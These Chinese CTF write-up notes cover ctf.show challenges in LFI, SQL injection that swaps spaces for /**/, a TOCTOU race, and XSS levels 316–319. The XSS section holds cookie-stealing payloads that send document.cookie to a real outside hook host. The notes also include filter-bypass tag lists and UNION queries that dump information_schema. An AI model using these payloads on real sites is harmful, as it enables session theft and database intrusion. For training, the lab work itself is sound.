GET /?url=/etc/nginx/nginx.conf
```

```text
root /var/www/html;
```

<font color="red">这一步是整题的关键：`include` 的视角是**整个文件系统**，而 nginx 只把 `/var/www/html` 暴露给浏览器。既然能读系统文件，就没必要被 webroot 框住。</font>

---

### 6.flag 在 webroot 上一级

```http
GET /?url=/var/www/flag.txt
```

```text
ctfshow{b8811611-4249-46d0-b7c0-d1c5fe49b36b}
```

为什么是上一级？出题人的习惯：webroot 里放业务代码，flag 放在 webroot **旁边**（`/var/www/` 而不是 `/var/www/html/`），这样浏览器直接访问不到，但 `include` 能读到。

---

### 7.复盘要点

| 步骤 | 目的 | 命令 |
|---|---|---|
| 1 | 证明能读文件 | `?url=/etc/passwd` |
| 2 | 排掉假 flag | `?url=/tmp/flag.txt` |
| 3 | 找真实 webroot | `?url=/etc/nginx/nginx.conf` |
| 4 | 读上一级 | `?url=/var/www/flag.txt` |

---

### 8.名词解释

- **LFI（Local File Inclusion）**：本地文件包含，用户能控制被包含的文件路径。
- **include vs readfile**：`include` 会执行 PHP 代码，`readfile` 只输出内容；本题用 `include` 读非 PHP 文件，等价于读取。
- **webroot**：Web 服务器对外暴露的目录（这里是 `/var/www/html`）。
- **干扰项**：出题人故意放的假 flag，用来消耗你的时间。

**一句话总结**：<font color="red">`include` 没有过滤，就先当读取器用；读 `/etc/passwd` 证明能读，读 `nginx.conf` 找到 webroot，再去 webroot 上一级的 `/var/www/flag.txt` 拿真 flag —— 别在 `/flag` 和 `/tmp/flag.txt` 上耗时间。</font>

---


## 十.ctfshow web7（Web-SQL注入 UNION 联合注入）

### 1.题目与思路

| 项 | 内容 |
|---|---|
| 题目 | ctf.show · web7 |
| 类型 | Web / SQL 注入（数字型注入 + UNION 联合查询，空格被过滤） |
| 入口 | `GET /index.php?id=` |
| 结果 | 3 列回显，读出库 `web7` 的 `flag` 表 |
| Flag | `ctfshow{a29a8ae9-7a6a-490b-9e66-4697a405ae75}`（本次环境，重开环境 flag 会变，以当次实例为准） |

**一句话思路**：`?id=1` 是文章详情页，`?id=1 and 1=1` 却回一句 `sql inject error` —— 这不是 MySQL 的语法报错，是源码里自己 `die()` 出来的；所以先别急着上 payload，先把"它到底在拦哪个字符"试清楚（结论：只拦空格），再用 `/**/` 当空格把整条 `union select` 重新拼回去。

---

### 2.先确认注入点，再看它在拦什么

```http
GET /index.php?id=1 HTTP/1.1
Host: 451e0c12-345d-48ab-8a1a-ad45d7544b17.challenge.ctf.show
```

返回 2133 字节，是《If》那篇文章：

![alt text](./images/weekly/image-107.png)

接着换几个 payload，看**响应长度**就够了 —— 正常文章页都是 2133 字节左右，被拦就是 345 字节的 `sql inject error`：

| payload | 长度 | 现象 |
|---|---|---|
| `?id=1` | 2133 | 正常文章 |
| `?id=1 and 1=1` | 345 | `sql inject error` |
| `?id=1/**/and/**/1=1` | 2133 | 正常文章 |
| `?id=1%09and%091=1` | 2133 | 正常文章 |
| `?id=1 union select 1,2,3` | 345 | `sql inject error` |



---

![alt text](./images/weekly/image-108.png)



---



对比第 2、3 行就能看出结论：<font color="red">`and` 这个词本身没被拦，被拦的是它两边的空格（0x20）；换成内联注释 `/**/` 或 URL 编码的 Tab `%09` 就活了。</font>换成注释后，页面又是完整那篇文章：

---
![alt text](./images/weekly/image-109.png)


---
再补一个细节：`?id=1'`（末尾带一个单引号）照样正常回显文章，说明闭合符号在这里**无关紧要** —— 源码大概是 `select * from page where id=$id`，数字型注入，没有用引号把变量包起来。这就是为什么后面的 payload 全都不需要 `'` 去闭合。

---

### 3.找"空格的替身"

三个候选实测：

```text
/**/   → 可用（MySQL 把内联注释当空白处理）
%09    → 可用（Tab 也是空白字符）
+      → 不可用（URL 里 + 会被解码成空格，等于自己撞墙）
```

顺带一条教训：`?id=1+and+1=1` 报的是 `sql inject error`，很多人会以为 `and` 被过滤了，其实是 `+` 解码出来的空格把它送进了 WAF。<font color="red">看报错先看"它拦的是哪个字符"，别先怀疑关键字。</font>

---

### 4.定列数、找回显位

```text
?id=-1/**/union/**/select/**/1,2,3
?id=-1/**/union/**/select/**/1,2,3,4
```

第一条页面里出现 `<h4>2</h4>` 和正文 `3`，说明**一共 3 列**，而且回显位很明确：

![alt text](./images/weekly/image-110.png)

| 列 | 出现在页面哪里 |
|---|---|
| 第 1 列 | 不显示（被 HTML 结构吃掉） |
| 第 2 列 | 标题的 `<h4>...</h4>` |
| 第 3 列 | 文章正文位置 |

第二条 4 列时整页没有文章输出（`union` 列数不匹配，MySQL 报错被吞掉），只剩 403 字节的骨架页。所以后面所有数据都往**第 2 列**塞。

关于 `-1`：原查询用 `id=1` 会先查出《If》，union 的结果只能追加在后面；改成 `-1`（一个查不到任何行的 id）让前半段空掉，页面上就只剩 union 自己的输出，干净。

---

### 5.爆库、爆表

```text
?id=-1/**/union/**/select/**/1,database(),3        → web7
?id=-1/**/union/**/select/**/1,version(),3         → 10.3.18-MariaDB
?id=-1/**/union/**/select/**/1,user(),3            → root@localhost
?id=-1/**/union/**/select/**/1,group_concat(table_name),3/**/from/**/information_schema.tables/**/where/**/table_schema=database()
                                                    → flag,page,user
```

![alt text](./images/weekly/image-111.png)

`user()` 是 `root@localhost` —— 数据库账号直接是 root，权限全开，`information_schema` 随便查。<font color="red">这也是这题为什么能一路 UNION 读到底：不需要堆叠、不需要文件读写，纯 select 就够。</font>

---

### 6.读 flag：先猜列名，再用十六进制正经查

先猜一次：

```text
?id=-1/**/union/**/select/**/1,group_concat(flag),3/**/from/**/flag
```

直接回显：

```text
ctfshow{a29a8ae9-7a6a-490b-9e66-4697a405ae75}
```

![alt text](./images/weekly/image-112.png)

表名就叫 `flag`，列名也叫 `flag`，所以这一步没花第二条请求。补一句：ctf.show 每重新开一次环境，库里的 flag 会重新生成（我前后两个实例拿到的值就不一样），<font color="red">写 WP 记的是当次实例的值，提交也以当前环境页面回显为准。</font>

出于"流程要完整"的强迫症，补一条正规查列名的：

```text
?id=-1/**/union/**/select/**/1,group_concat(column_name),3/**/from/**/information_schema.columns/**/where/**/table_name=0x666c6167
```

回显 `flag`。

这里特意把 `'flag'` 写成 `0x666c6167`，是 `0x66 6c 61 67` 逐字节转十六进制的结果 —— <font color="red">当引号、空格都可能被 WAF 盯上的时候，字符串字面量用十六进制写法最稳，不用管转义，也不占空格。</font>

---

### 7.复盘要点

| 步骤 | 目的 | payload | 响应长度 |
|---|---|---|---|
| 1 | 确认注入点 | `?id=1` | 2133 |
| 2 | 确认拦的是空格不是关键字 | `1 and 1=1` / `1/**/and/**/1=1` | 345 / 2133 |
| 3 | 找空格替身 | `/**/`、`%09` | — |
| 4 | 定列数 + 回显位 | `-1/**/union/**/select/**/1,2,3` | 439 |
| 5 | 爆库表 | `database()`、`information_schema.tables` | 442 / 452 |
| 6 | 取 flag | `group_concat(flag) from flag` | 483 |

---

### 8.踩坑记录

- **`1+and+1=1` 报错不等于 `and` 被禁**：`+` 解码成空格，是空格踩了规则。
- **`sql inject error` 是自定义拦截，不是数据库报错**：MySQL 的报错会带 `You have an error in your SQL syntax`，这里只有一句人话，说明是 PHP 里 `if(过滤到了) die()`。
- **`1/**/union/**/select/**/1,2,3` 有回显，`1 union select 1,2,3` 直接报错**：同一段逻辑，差的就是空格。
- **flag 会随环境变**：同一个 challenge 重开容器，`flag` 表里的值会重新生成，别拿旧截图里的值去提交。
- **别一上来就 sqlmap**：这题只有"空格"一道坎，手工五条请求就出 flag，跑工具反而要处理它的 `--tamper` 和误报。

---

### 9.名词解释

- **数字型注入**：SQL 里变量没被引号包裹（`where id=$id`），所以不用闭合引号，直接拼 `and`、`union`。
- **UNION 联合查询**：把第二条 `select` 的结果接到第一条后面一起返回；要求两边列数一致，所以先定列数。
- **回显位**：union 的结果里，哪一列会被页面的哪个位置打印出来；找到它才能把数据"读出来"。
- **information_schema**：MySQL/MariaDB 自带的元数据库，存着所有库、表、列的名字，`tables`、`columns` 两张表最常用。
- **group_concat()**：把一列的多行值拼成一个字符串，一次请求就能把整列拉完，比逐行 `limit` 快得多。
- **内联注释 `/**/`**：MySQL 里 `/* */` 之间的内容会被当注释忽略，但它同时充当了"空白分隔符"，所以常被用来代替被过滤的空格（`union/**/select`）。
- **WAF**：Web 应用防火墙，这里是一个很朴素的字符黑名单，只拦了空格。
- **`0x666c6167`**：字符串 `flag` 的十六进制写法，MySQL 会把它当字符串字面量用，用来绕引号过滤。

**一句话总结**：<font color="red">这题只设了一道门 —— 空格。先用"长度 2133 / 345"把"拦的是空格而不是 and"试出来，再用 `/**/` 和 `%09` 当空格、`-1` 清场、第 2 列接回显，`information_schema` 报出 `flag,page,user` 三张表，最后 `group_concat(flag) from flag` 一把梭；数字型注入连引号都不用闭合，全程五条请求，不需要任何脚本。</font>

---


## 十一.ctfshow 红包题第六弹（Web-条件竞争 TOCTOU）

### 1.题目与思路

| 项 | 内容 |
|---|---|
| 题目 | ctf.show · 红包题第六弹 |
| 类型 | Web / 条件竞争（TOCTOU）+ 哈希校验绕过 |
| 入口 | `GET /`、`GET /login.php?u=&p=`、`POST /check.php?token=` |
| 结果 | 抢在 `md5_file()` 与 `hash_file()` 之间改写 `flag.dat`，服务端回 flag |
| Flag | `ctfshow{c54ba66d-ddf9-45b9-b80d-72a268af9213}`（本次环境，重开环境会变） |

**一句话思路**：页面看着是个登录框，实际登录那段只是个幌子 —— 真正干活的是 `check.php`：它先把 token 跟 `md5(date('i'))` 对一下，再把 POST 体整段覆盖写进 `flag.dat`，然后要求 `flag.dat` 与 `key.dat` 的 **MD5 相同、SHA512 不同**。这两个条件正常不可能同时成立，唯一的路是让另一条请求在"算完 MD5、还没算 SHA512"的那个缝隙里把文件换掉 —— 也就是条件竞争。

---

### 2.页面只是壳，先看它把请求发去哪

![alt text](./images/weekly/image-113.png)

页面上就是用户名、密码、登录按钮，但真正的逻辑全在这段前端 JS 里：

```javascript
xhr.open('GET', "login.php?u="+u+"&p="+p);        // 第一步：登录，返回一份二进制
xhr.responseType = 'arraybuffer';
...
oReq.open("POST", "check.php?token="+token+"&php://input", true);  // 第二步：把二进制丢给 check.php
oReq.send(data);
```

两个关键点：

- `token` 不是随机数，是**直接写死在 HTML 里的常量** `b4b147bc522828731f1a016bfa72c073`，说明它跟用户名密码无关；
- 后面那个 `&php://input` 是个障眼参数，真正读请求体的还是 `check.php` 里的 `file_get_contents('php://input')`。

顺手试了下 `login.php`：`?u=1&p=1` 恒定回 27 字节的 `username or password error!`，`' or 1=1#`、`union select` 也全是同一句话，**没有任何 SQL 报错或长度差异** —— 它不是注入点，就是个摆设。所以这题的正道在 `check.php`，直接跳过登录。

---

### 3.把 token 的规则对上：md5(当前分钟)

页面里那个 32 位十六进制，第一反应是 MD5。抓页面时服务器时间刚好是整分（`Date` 头 `11:00:55`），试一下"分钟数"：

```text
md5("00") = b4b147bc522828731f1a016bfa72c073   ← 和页面里的 token 一致
md5("04") = 7d0665438e81d8eceb98c1e31fca80c1
```

<font color="red">token = `md5(date('i'))`，`date('i')` 是两位的分钟（带前导零），所以它**每分钟变一次**。</font>这意味不能拿页面里那个旧 token 去发包，必须在**发请求的同一分钟**现算一次，跨分钟就必然 `token error`。

---

### 4.key.dat 就摆在网站根目录

原题是 `web.zip` 源码泄露里带出 `check.php.bak`，这个实例更直接 —— 目录里就有 `key.dat`：

```http
GET /key.dat HTTP/1.1
Host: ef810bd6-897c-4bc6-8ac6-446342623870.challenge.ctf.show
```

返回 192 字节（内容是 `Hello World!` 开头的一小段二进制），MD5：

```text
dc107076e77b31c6142b584defd2b125
```

<font color="red">拿到 key.dat 就等于拿到了"MD5 那一关"的答案，剩下的只剩 SHA512 这一关怎么绕。</font>用 `curl -o` 直接落盘，别用 `Get-Content` 读，那样会把二进制当文本处理、换行被改写，MD5 立刻就不对了。

---

### 5.反推 check.php 的判断流程

按行为推出来的逻辑大概是这样：

```php
$token = md5(date('i'));
if ($_GET['token'] !== $token) { echo '{"error":"1","errormsg":"token error"}'; exit; }

$data = file_get_contents('php://input');
file_put_contents('flag.dat', $data);          // 覆盖写，不是追加

if (md5_file('flag.dat') === md5_file('key.dat')) {
    if (hash_file('sha512', 'flag.dat') !== hash_file('sha512', 'key.dat')) {
        // success = 1，把 flag 拼进 msg
    } else {
        // errormsg = "same file"
    }
} else {
    // errormsg = "md5 error"
}
```

验证也很干脆：

```bash
# 只传 key.dat 本身
curl -sk -X POST --data-binary @key.dat "…/check.php?token=<md5(当前分钟)>"
# => {"success":"0","msg":"","error":"1","errormsg":"same file"}

# 传随便一份内容
curl -sk -X POST --data-binary @junk.bin "…/check.php?token=<md5(当前分钟)>"
# => {"success":"0","msg":"","error":"1","errormsg":"md5 error"}
```

两个回显正好对应两个分支：**传 key.dat → MD5 过、SHA512 也过 → `same file`；传别的 → MD5 就挂 → `md5 error`**。也就是说"MD5 相同且 SHA512 不同"这条件，靠一份文件永远满足不了。

---

### 6.打时间差：让文件在两次哈希之间被换掉

`md5_file()` 和 `hash_file()` 是两次独立读盘，中间没有任何锁。<font color="red">只要在 A 请求算完 MD5、还没开始算 SHA512 的这几微秒里，B 请求把 `flag.dat` 覆写成别的内容，A 就会看到"MD5 对得上、SHA512 对不上"，直接把 flag 吐出来。</font>

这不能靠手点，得并发。我用 PowerShell 直接拉起 300 个 `curl` 进程，一半发 `key.dat`、一半发 300 字节杂物，交错着打：

```powershell
$t = Md5Str((Get-Date).ToString('mm'))     # 现算当前分钟的 token
for($i=0;$i -lt 300;$i++){
  $f = if($i % 2 -eq 0){'key.dat'}else{'junk.bin'}
  Start-Process curl.exe -ArgumentList @('-sk','-X','POST','--data-binary',"@$f","$url/check.php?token=$t") `
    -RedirectStandardOutput "o$i.txt" -NoNewWindow
}
```

每份输出单独落文件，跑完统一扫 `success":"1"`。这次**第 48 个请求命中**：

```json
{"success":"1","msg":"\u4eba\u8138\u8bc6\u522b\u6210\u529f!ctfshow{c54ba66d-ddf9-45b9-b80d-72a268af9213}","error":"0","errormsg":""}
```

`\u4eba\u8138\u8bc6\u522b\u6210\u529f` 就是"人脸识别成功"，后面直接拼着 flag。

---

### 7.复盘要点

| 步骤 | 目的 | 动作 |
|---|---|---|
| 1 | 找真正的入口 | 读前端 JS，确认逻辑都在 `check.php` |
| 2 | 排除 login | `login.php` 各种 payload 回显恒定 27 字节，不是注入点 |
| 3 | 对出 token 规则 | `md5("00")` 与页面 token 一致 → `md5(date('i'))` |
| 4 | 拿 MD5 答案 | `GET /key.dat`，192 字节，`curl -o` 落盘 |
| 5 | 验证两个分支 | `key.dat` → `same file`；杂物 → `md5 error` |
| 6 | 打竞争 | 300 并发，一半 key 一半杂物，命中第 48 个 |

---

### 8.踩坑记录

- **token 不能抄页面里的**：它是渲染那一刻的分钟，隔一分钟就废，必须请求时现算，且 `date('i')` 带前导零（`"04"` 不是 `"4"`）。
- **key.dat 必须用 `curl -o` 原样下载**：`Get-Content` 会按行拆分再拼回，二进制里的 `0x0A`、`0x0D` 被改写，MD5 直接变。
- **`flag.dat` 是覆盖写**：所以并发里两种内容要交错发，先全发 key 再全发杂物是打不出缝隙的。
- **等待回显别看"请求成功"**：`same file`、`md5 error` 都是 HTTP 200，只有 `success":"1"` 才算赢。
- **别写 python 脚本**：这题只需要"同一分钟、同一时刻、两种内容"，PowerShell 起 `curl` 进程就够，脚本反而要处理会话和线程池。

---

### 9.名词解释

- **TOCTOU（Time-of-Check to Time-of-Use）**：检查和使用之间存在时间差，检查时文件是 A，使用时已经被换成 B。
- **条件竞争**：多个请求同时操作同一份资源，谁先谁后不确定，靠"抢时序"拿到非预期结果。
- **`md5_file()` / `hash_file()`**：PHP 里对**文件内容**算哈希的函数，各读一次盘，互不加锁。
- **`date('i')`**：PHP 取"分钟"，两位、带前导零，所以 `md5(date('i'))` 每分钟换一个值。
- **覆盖写 vs 追加写**：`file_put_contents($f,$d)` 覆盖；带 `FILE_APPEND` 才是追加，这题是覆盖，才能被"换掉"。
- **`arraybuffer`**：前端把响应当二进制收，说明 `login.php` 原本要回一份文件流（这里用不上）。

**一句话总结**：<font color="red">登录框是幌子，真入口是 `check.php`；token 就是 `md5(当前分钟)`，`key.dat` 直接可下，于是"MD5 相同"这关白送；真正要绕的是"SHA512 必须不同"—— 只能在 `md5_file()` 和 `hash_file()` 之间把 `flag.dat` 换掉，300 个并发 curl 交错打，第 48 个请求抢进了那道缝。</font>
# week 7
## XSS专练
#### <font color="red">在开始练题之前我先简述一下我理解的xss
##### ：首先它分为3个部分反射型xss，存储型xss，DOM型xss
##### 1.反射型xss，将我所输入的payload包含外带网址要读取的新消息，将其输##### 入到留言框等地方，我将生成的链接发给受害人，当他点击这个链接并登录账号就会，在我的网址上（外带网址里显现出cookie等数据），如果该网站的校验不严格（没开httponly，没将“<“等特殊符号转义 ）或者说账号登陆看cookie里的session
##### 2.存储型xss，我写的payload被永久拼进了服务器代码中，以后任何用户登陆进去都会触发我留下的攻击
##### 3.xss能成功的主要原因，浏览器会自动阅读HTML，当看到如
```
<scipt>,<body>,<svg>等事件标签就会自动执行其中的js代码
```
4.一般情况下我们要看看自己输入的内容被拼进了哪里，比如HTML文本区<div》，url地址栏（这时就要用到JavaScript伪协议）还有js代码属性串里，我们需要针对性的构造payload，比如用这几个闭合前面 “ " ” “ ' ”  “ > ”

</font>

### 316
##### 1.这个题先看看有没有注入点，看看浏览器能执行什么事件标签，先试< scrpt>
```
payload:<script>alert(1)</script>
```
![alt text](image-104.png)
![alt text](image-103.png)
得出能包含cookie外带网址(不是靶机网址)
```
构造payload：<script>location.href='网址/?c='+document.cookie</script>
```
#### <font color="red">2.这里因为我没有自己的网址，所以用的是其他平台上面有的网址，不过他们固定的脚本，及访问后会执行他们写好的脚本，我不需要构建脚本但我会将本后的脚本及执行原理阐释清楚；平台脚本版是 "读 cookie + 上报" 都封装在远程 JS 里。手写版就是把这几步**摊开自己写**，你能看清每一步。
</font>

![alt text](image-105.png)

补充了
![alt text](image-106.png)
### 317
#### 1.算了虽然平台的工具很不错，但还是要亲身体会好一点，我将我的blog改造了一下
##### 2.原本的< script>已经被过滤了，大小写也是一样的
###可以尝试一下
```
- <img src=x onerror=alert(1)>
```

![alt text](image-109.png)

< img>事件标签被成功执行，证明可以通过它构建外带网址获取cookie

### 2.payload脚本
```
`<img src=x onerror="this.src='//firefly.xiyue-chao.com/hook-x7k2?c='+document.cookie">`
```
##### <font color="red">1.详细解释
#### onerror 详解：它为什么必然触发

**1) 它是什么**
`onerror` 是 HTML 元素的**事件属性**（event handler attribute，DOM0 级绑定），语义是"这个元素加载资源失败时，执行引号里这段 JS"。对照组是 `onload`——资源**加载成功**才跑。一个管失败，一个管成功。

`src` 是 **source（源）** 的缩写，是标签上的一个**属性**，用来告诉浏览器 "这个资源要去哪里加载"。

#### 2.拆开看这条 payload

```
<img src=x onerror="this.src='//firefly.xiyue-chao.com/hook-x7k2?c='+document.cookie">
└─┬─┘ └┬┘ └─┬──┘ └──────────────────────────┬──────────────────────────┘
标签名  属性名  属性值              事件处理代码
```

三个部分的分工：

- **`<img>`**：图片标签；
- **`src=x`**：让浏览器去加载地址为 `x` 的图片；
- **`onerror="..."`**：加载失败时执行的 JS。

#### 3.为什么必须写 `src`

浏览器解析到 `<img>` 时会**立刻**去请求 `src` 指向的地址。这是 XSS 里最关键的一点 ——**不用等用户点任何东西，标签一出现就自己跑起来**，比 `<script>` 更隐蔽，而且能绕过 "只过滤 script 标签" 的规则（317 正是这种情况）。

如果只写 `<img onerror=...>` 不给 `src`，浏览器认为没有资源要加载，就不会失败，也就**不会触发 onerror**。所以 `src` 是这套 payload 的 "点火器"。

#### 4.为什么值是 `x`

`x` 是**故意写错的地址**。它没有协议、没有域名，浏览器按相对路径补全成：

```
http://靶场域名/x
```

服务器上根本没有 `/x` 这个文件，返回 **404**；返回的内容不是图片，浏览器解码失败 → 触发 `onerror` → 执行你写的 JS。

`x` 可以是任意必然失败的值，比如 `src=x`、`src=1`、`src=//0`、`src=.`，效果一样。名字随便起，重点是 "**一定要失败**"。

#### 5.完整时间线（这样就懂它为什么 "自动执行"）

1. HTML 解析到 `<img src=x ...>`，立刻向 `/x` 发起请求；
2. 服务器回 404 或一段网页，不是图片数据；
3. 浏览器尝试当图片解码，失败；
4. 触发 `onerror` 事件 → 执行 `this.src='//...hook?c='+document.cookie`；
5. 这句又把 `src` 改成你的 hook 地址，浏览器发第二个请求，cookie 就沿着 URL 带出去了。

> 
> 顺带一个坑：第 5 步改了 `this.src` 后，如果新地址也加载失败，会**再次触发 onerror**，形成死循环。所以外带地址要能真正返回一张图（你 Worker 返回的是 1×1 透明 GIF，正好闭合这个环）。

#### 6.同一位置的 `src` 还有别的含义


| 标签 | `src` 指向 |
| --- | --- |
| `<script src=...>` | 外部 JS 文件，**会执行** |
| `<iframe src=...>` | 嵌套的页面 |
| `<img src=...>` | 图片，**不会执行**，只能借 `onerror` 借道 |
| `<video>/<audio> src=...` | 音视频，加载失败触发 `onerror` |

最后那张表解释了一件事：`<img>` 的 `src` 本身**不执行代码**，它只是 "负责失败"；真正干活的是 `onerror` 里那串 JS。这也是为什么 317 过滤 `<script>` 却打不死你的原因 —— 你没用 script，用的是 img 的失败回调。

#### 7.简记

`src` = 让浏览器去拉一个**注定失败**的东西，`onerror` = 失败后领到的**执行机会**。

**额外) 不只 img 有 onerror，“加载失败”这套逻辑通用**
```js
<script src=x onerror=alert(1)></script>
<link rel=stylesheet href=x onerror=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
<video><source src=x onerror=alert(1)></video>
```

`<img>` 进黑名单时，以上这些都是等价替补：**资源加载失败 → 触发 error → 执行属性里的代码**。

</font>




![alt text](image-108.png)


```
外带 payload 除了偷 cookie（`c=`），还把 **当前页面的完整地址**（`location.href`）一起发到 hook，存成 `u=`。

> 
> `location.href` = 浏览器地址栏此刻的完整网址。

所以 `u=` 就是 bot 的 "报到地址"：**JS 在哪个页面执行，这个字段就记哪个页面的网址**。它等于 bot 自己招供了后端还藏着哪些页面。

## 把那行 `u=` 拆开看


http://127.0.0.1 / target.php ? key=ctfshow_bot_key
└──────────┬──────────┘   └───┬────┘   └──────┬──────┘
        访问视角              页面路径         进门钥匙


- **`127.0.0.1`**：bot 跑在靶机本机，用本机回环地址访问自己（自己访问自己）；从外网打时，换成你挑战页的域名。
- **`target.php`**：后端除了首页 `index.php`，还有这个 php 页面。
- **`key=ctfshow_bot_key`**：进这个页面要带的参数，值就是后端认的 bot 口令。
```
![alt text](image-107.png)


## 318

### 1.为什么轮到 svg

`<script>` 在前两题被过滤；`<img>` 在 317 里能用，但在 319 的环境里被黑名单整个拦掉。318 换一个"自带加载事件、又不在黑名单里"的标签，svg 正好两个条件都满足。

```
<svg onload=alert(1)>
```

弹了。`</svg>` 可以不加，浏览器自己会补闭合——过滤只认开始标签的时候，这种省法有时候还能少挨一条规则。

![318 的 hook 记录](image-110.png)

### 2.payload 与每一段的作用

```
<svg onload="new Image().src='//firefly.xiyue-chao.com/hook-x7k2?c='+document.cookie">
```

拆开看：

| 部分 | 作用 |
| --- | --- |
| `<svg>` | 一个自带 `load` 事件的标签，浏览器解析完这个元素就触发 |
| `onload="..."` | 元素加载完成时执行的 JS，这里就是"代码入口" |
| `new Image()` | 在内存里造一个游离的 `<img>` 对象，不上屏、不占位置 |
| `.src=...` | 给它赋值，浏览器立刻发一次 GET |
| `//firefly.xiyue-chao.com/hook-x7k2` | 我的接收端，`//` 是协议相对地址，页面是 http 就跟着走 http |
| `?c=` | 参数名，接收端按 `c` 取值 |
| `+document.cookie` | 把当前域的 cookie 拼到 URL 后面 |

一句话：**svg 负责"什么时候跑"，new Image() 负责"把数据送出去"**，两件事是分开的。

### 3.为什么不用 `location.href`

| 写法 | 结果 |
| --- | --- |
| `location.href='//hook?c='+document.cookie` | 页面直接跳走，bot 离开靶机 |
| `new Image().src='//hook?c='+document.cookie` | 只发一个请求，页面原地不动 |

盲打时 bot 抢到的页面往往只有几秒，跳走等于把后续所有操作（读别的页面、改密码、再打一发）全断掉。所以能 `new Image()` 就别用 `location`。

### 4.svg 的 onload 和 img 的 onload 不是一回事

- `img` 的 `onload`：图片**真的下载成功**才触发，要等网络；
- `svg` 的 `onload`：元素**解析完成**就触发，不依赖任何外部资源。

这就是 svg 在"图片被拦、外域又慢"的环境里更顺手的原因——它根本不需要等一张图下来。

### 5.简记

<font color="red">svg 的价值是"零网络依赖的 onload"，`new Image()` 的价值是"只发请求、不跳页"，两个拼起来才是这条 payload。</font>



## 319

![319 的 hook 记录](image-111.png)

### 1.先试什么

`<script>` 和前面一样被过滤，`<img>` 我又试了一次最基础那句：

```
<img src=x onerror=alert(1)>
```

提交上去一点动静都没有，连弹窗都不弹，说明黑名单里明确有 `img`（大概率把 `onerror` 一起拦了）。这是**被过滤**，不是外带地址写错——真要是地址的问题，`alert(1)` 也该弹。

### 2.payload 与每一段的作用

换掉标签和事件，下面两条都能过，cookie 和 flag 都回来了：

```
<input autofocus onfocus="new Image().src='//firefly.xiyue-chao.com/hook-x7k2?c='+document.cookie">

<body onload="new Image().src='//firefly.xiyue-chao.com/hook-x7k2?c='+document.cookie">
```

两条的后半段一模一样，只差"挂在哪个标签、靠哪个事件"：


| 部分 | 作用 |
| --- | --- |
| `<input>` / `<body>` | 换一个自带事件、又不在黑名单里的标签 |
| `autofocus` | 让浏览器自动把焦点交给它，不用人点 |
| `onfocus="..."` | 一拿到焦点就执行 |
| `onload="..."` | 文档加载完执行 |
| `new Image()` | 内存里造一个游离的 img 对象，不上屏 |
| `.src=...` | 给它赋值，浏览器立刻发一次 GET |
| `//firefly.xiyue-chao.com/hook-x7k2` | 我的接收端，`//` 是协议相对地址 |
| `?c=` | 参数名，接收端按 `c` 取值 |
| `+document.cookie` | 把当前域的 cookie 拼到地址后面 |

一句话：**前半段决定"什么时候跑"，`new Image()` 那半段决定"数据怎么出去"**，两件事是分开的。

### 3.为什么 `<input autofocus onfocus>` 能成

`autofocus` 是浏览器自己的行为：元素一插进文档，浏览器立刻把焦点给它；焦点一变就触发 `focus`，`onfocus` 里的代码当场执行。

它不等网络、不等 load、也不等用户点，**解析到这个标签就跑**，这是盲打里最稳的一类。

### 4.为什么 `<body onload>` 也能成（容易懵）

页面上本来就有 body，我这段 payload 是被拼在 `<div>` 里面的，等于文档里出现了第二个 `<body>`。HTML 解析器遇到重复的 body **不会新建元素**，而是把新标签上的属性**合并**进已有的那个 body（已经有的同名属性不覆盖）。

所以实际发生的事是：`onload` 被挂到了真正的 body 上，`<body>` 这个标签本身被丢掉，页面看不出任何变化。

挂上去的时候文档还在解析，`load` 事件还没到；等 layui 那些 css/js 都加载完，`load` 一触发就执行。而且 headless 的 bot 打开页面默认就是等 load，等于它一定会等到这一刻，反而比 onfocus 更"守时"。

### 5.两个放一起比


| 写法 | 什么时候跑 | 靠什么 | 风险 |
| --- | --- | --- | --- |
| `<input autofocus onfocus>` | 解析到元素那一下 | 浏览器自动聚焦 | 几乎没有 |
| `<body onload>` | 文档和子资源全部加载完 | 重复 body 的属性合并 | 外链资源卡住会拖慢；注入发生在 load 之后就不触发 |

一个"早"，一个"晚但稳"，都能赶在 bot 关页面之前跑完。

### 6.`<img>` 被拦之后怎么换

1. **先用 `alert(1)` 确认**：`<img src=x onerror=alert(1)>` 不弹，就说明是过滤，别再折腾外带地址；
2. **看返回的 HTML**：`img` 标签被整个删掉，还是标签在、`onerror` 被删，决定你是要换标签还是换事件；
3. **换标签**：`svg`、`input`、`details` 这些不带 img 的；
4. **换事件**：`onfocus`（配 autofocus）、`ontoggle`、`onanimationstart`，触发条件一样是零交互。

### 7.简记

<font color="red">`<img>` 是被黑名单直接拦死的，别再怀疑地址；绕法是换掉"标签和事件名"——`new Image()` 不含 `img`，`onfocus` 不在名单里，`<input autofocus>` 解析到就跑，`<body onload>` 靠属性合并等 load 触发，两个都不靠用户点。</font>

---

## ctf+：extract + trim + php://input
![ctf+ 源码](image-113.png)
### 1.源码
![ctf+ 源码细节](image-114.png)
#### 1.这个题有4个if条件的有点复杂，需要仔细分析
##### 1.解析
- extract() 把数组的键名变成变量名、键值变成变量值，导入当前作用域。
```php
$arr = ['a' => 'new', 'b' => 123];
extract($arr);
// 等价于： $a = 'new';  $b = 123;

include 'flag.php';     // ① 先定义了 $flag
extract($_GET);         // ② 再把 URL 参数变成变量（覆盖 $flag！）
if (isset($wsf)) {      // ③ 这里的 $wsf 就是 URL 里的 wsf
```
<font color="red">也就是说如果我输入url里是wsf=AAA，那么将会变成\$wsf=AAA
那就成了“if (isset(\$wsf))”的开关 + “if (\$xmm == \$wsf)”的比较值
若此时刚好\$xum=AAA那么就绕过了
</font>

##### 2.isset解释

```
isset($x) 判断变量是否“已声明且值不为 null”，返回 true / false。

补充两点：

它只看存在性，不管内容：""、"0"、0、false、[] 都算“已设置”。
在本题里 isset($wsf) 等价于“URL 里有没有 wsf 参数”，?wsf=（空值）也会返回 true。
```

##### 3.empty解释

```
empty($x)：判断变量是否“为空”，返回 true 的情况包括——未定义、null、""、"0"、0、0.0、false、[]。

一句话对照：isset 只问“在不在”，empty 连“有没有用”一起问——特别注意 "0" 在 empty 眼里是“空”的，本题 xlq=0 就是被这一条拦掉的。
```

##### 3.file_get_contents(\$zm)解释
1. 打开 \$zm 指向的流
2. 从当前位置一路读到 EOF（文件末尾）
3. 把全部字节拼成一个 string 返回
4. 关闭流（函数内部自动）
一句话：file_get_contents(\$zm) = “把 \$zm 指向的东西（本地文件或流）从头到尾读成一个字符串，读失败返回 false 并报警告，读成功也不打印，只交给后面的代码用”。

##### 4.trim
trim() = 删掉字符串首尾的空白类字符
```
只处理两端，中间内容一个字节都不动；
